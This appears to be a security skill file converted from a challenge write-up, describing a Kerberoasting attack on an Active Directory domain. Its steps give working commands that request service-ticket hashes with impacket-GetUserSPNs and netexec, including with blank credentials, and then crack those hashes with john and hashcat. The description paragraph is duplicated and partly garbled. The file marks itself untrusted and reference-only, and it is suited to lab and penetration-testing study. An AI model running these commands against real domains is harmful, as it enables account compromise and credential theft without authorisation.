---
id: challenge-kerberoasting-attack-ff2669
name: kerberoasting attack
description: If we have a password hash of a user, we might be able to find another user credential using the hash. After finding hashes, we can crack it or use for pass-the-hash attack. To crack, run the following commands: Note that we may need to modify the hash format a bit so that john or hashcat can recognize it.
category: pwn
triggers: [kerberoasting attack, general, unknown, kerberoasting, attack]
tools: [hashcat, john]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-001aab1e62bb
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# kerberoasting attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-001aab1e62bb.json` (`TECH-8D1B5B71613A8B6F`)
**Source validation:** `imported`

## When to use

- kerberoasting attack
- general
- Unknown

## Steps

### 1. Attack

If we have a password hash of a user, we might be able to find another user credential using the hash. After finding hashes, we can crack it or use for pass-the-hash attack. To crack, run the following commands: Note that we may need to modify the hash format a bit so that john or hashcat can recognize it.

```bash
impacket-GetUserSPNs -hashes : example.local/username -outputfile hashes.txt
# Without pre-authentication
# -no-preauth: https://github.com/SecureAuthCorp/impacket/pull/1413
impacket-GetUserSPNs -no-preauth username -usersfile users.txt -dc-host  example.local/

netexec ldap  -u username -p password --kerberoasting output.txt
netexec ldap  -u '' -p '' --kerberoasting output.txt
```

### 2. Attack (command 2)

If we have a password hash of a user, we might be able to find another user credential using the hash. After finding hashes, we can crack it or use for pass-the-hash attack. To crack, run the following commands: Note that we may need to modify the hash format a bit so that john or hashcat can recognize it.

```bash
john --format=krb5tgs --wordlist=wordlist.txt hash.txt
# or
hashcat -m 13100 -a 0 hash.txt wordlist.txt
# or
hashcat -m 19600 -a 0 hash.txt wordlist.txt
# or
hashcat -m 19700 -a 0 hash.txt wordlist.txt
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
